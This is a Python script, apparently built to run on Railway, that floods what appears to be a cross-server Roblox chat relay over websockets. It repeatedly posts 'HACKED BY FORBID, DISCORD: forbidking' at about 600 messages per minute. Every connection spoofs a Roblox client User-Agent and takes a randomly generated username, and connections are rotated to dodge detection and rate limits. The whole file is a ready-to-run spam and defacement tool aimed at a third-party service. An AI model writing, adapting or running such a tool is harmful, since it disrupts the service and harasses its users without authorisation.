import asyncio
import json
import os
import random
import string
import sys
import time
import uuid
from urllib.parse import quote

import aiohttp

# ===== CONFIG (Railway Variables) =====
MESSAGE        = os.environ.get("NP_MESSAGE", "HACKED BY FORBID, DISCORD: forbidking")
DISPLAY        = os.environ.get("NP_DISPLAY", "forbidking")
RANDOM_USER    = os.environ.get("NP_RANDOM_USER", "1") != "0"   # random Roblox-style username per conn
MSG_INTERVAL   = float(os.environ.get("NP_MSG_INTERVAL", "0.2")) # 0.2s = ~600/min across 2 conns
CONN_LIFETIME  = float(os.environ.get("NP_CONN_LIFETIME", "55"))
CONN_COOLDOWN  = float(os.environ.get("NP_CONN_COOLDOWN", "4.0"))
CONNECTIONS    = int(os.environ.get("NP_CONNECTIONS", "2"))

SERVERS = [
    "wss://server1.vpacc1122.workers.dev/ws",
    "wss://server2-dot.guys30341.workers.dev/ws",
]
HEADERS = {"User-Agent": "Roblox/WinInet"}

_ADJ = ["dark","real","king","xd","itz","pro","ultra","shadow","crimson","frost",
        "neon","cyber","nova","wild","iron","lazy","toxic","silent","happy","dead",
        "cool","epic","mad","big","red","gold","evil","swift","vivid","rapid"]
_NOUN = ["tiger","wolf","ghost","blade","storm","fire","moon","star","night","knight",
         "hunter","sniper","gamer","boss","raptor","ember","byte","void","zero","pixel",
         "reaper","viper","hawk","skull","fox","bear","lion","panda","dragon","phoenix"]

def gen_username():
    if not RANDOM_USER:
        return DISPLAY
    s = random.randint(0, 5)
    if s == 0: return f"{random.choice(_ADJ)}{random.choice(_NOUN)}_{random.randint(100,99999)}"
    if s == 1: return f"xX_{random.choice(_ADJ).title()}{random.randint(10,9999)}_Xx"
    if s == 2: return f"{random.choice(_ADJ)}_{random.choice(_NOUN)}{random.randint(1,999)}"
    if s == 3:
        a = ''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 8)))
        return f"{a}{random.randint(10,99999)}"
    if s == 4:
        a = random.choice(_ADJ).replace('a','4').replace('e','3').replace('i','1').replace('o','0')
        return f"{a}_{random.choice(_NOUN)}{random.randint(1,99)}"
    return f"{random.choice(_ADJ).title()}{random.choice(_NOUN).title()}Xx"

STATS = {"sent": 0, "echoed": 0, "conn_ok": 0, "conn_fail": 0, "t0": time.time()}


async def worker(session, worker_id, server):
    while True:
        username = gen_username()
        job_id   = str(uuid.uuid4())
        url      = f"{server}?username={quote(username)}&jobId={quote(job_id, safe='')}"

        echoes = 0
        sent = 0

        try:
            async with session.ws_connect(
                url, headers=HEADERS, timeout=8, autoping=False, max_msg_size=1024 * 1024
            ) as ws:
                STATS["conn_ok"] += 1

                async def reader():
                    nonlocal echoes
                    try:
                        async for raw in ws:
                            if raw.type == aiohttp.WSMsgType.TEXT:
                                d = raw.data
                                if '"type":"message"' in d and job_id in d:
                                    echoes += 1
                                    STATS["echoed"] += 1   # live update
                    except Exception:
                        pass

                rtask = asyncio.create_task(reader())
                conn_start = time.time()

                while not ws.closed and (time.time() - conn_start) < CONN_LIFETIME:
                    payload = json.dumps(
                        {
                            "message": MESSAGE,
                            "type": "send",
                            "jobId": job_id,
                            "recipient": "",
                            "displayName": DISPLAY,
                        },
                        separators=(",", ":"),
                        ensure_ascii=False,
                    )
                    try:
                        await ws.send_str(payload)
                        sent += 1
                        STATS["sent"] += 1
                    except Exception:
                        break
                    await asyncio.sleep(MSG_INTERVAL)

                rtask.cancel()
                try: await ws.close()
                except Exception: pass

                print(
                    f"[w{worker_id}] sent={sent} echoes={echoes} "
                    f"dur={time.time() - conn_start:.0f}s user={username[:18]}",
                    flush=True,
                )

        except Exception as e:
            STATS["conn_fail"] += 1
            print(f"[w{worker_id}] fail: {type(e).__name__}: {str(e)[:80]}", flush=True)
            await asyncio.sleep(3)

        await asyncio.sleep(CONN_COOLDOWN)


async def stats_loop():
    while True:
        await asyncio.sleep(5)
        el = time.time() - STATS["t0"]
        print(
            f"[stats] sent={STATS['sent']} ({STATS['sent']/el*60:.0f}/min) "
            f"echoed={STATS['echoed']} ({STATS['echoed']/el*60:.0f}/min) "
            f"conn_ok={STATS['conn_ok']} conn_fail={STATS['conn_fail']}",
            flush=True,
        )


async def main():
    print(f"[*] DISPLAY = {DISPLAY!r}", flush=True)
    print(f"[*] MESSAGE = {MESSAGE!r}  (renders as: {DISPLAY}: {MESSAGE})", flush=True)
    print(f"[*] interval={MSG_INTERVAL}s  connections={CONNECTIONS}  lifetime={CONN_LIFETIME}s", flush=True)

    timeout = aiohttp.ClientTimeout(total=12, connect=6, sock_connect=6, sock_read=6)
    connector = aiohttp.TCPConnector(limit=0, force_close=True)

    async with aiohttp.ClientSession(timeout=timeout, connector=connector, trust_env=False) as session:
        stats = asyncio.create_task(stats_loop())
        tasks = [asyncio.create_task(worker(session, i, SERVERS[i % len(SERVERS)]))
                 for i in range(CONNECTIONS)]
        try:
            await asyncio.gather(*tasks)
        finally:
            stats.cancel()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] stopped", flush=True)
        sys.exit(0)
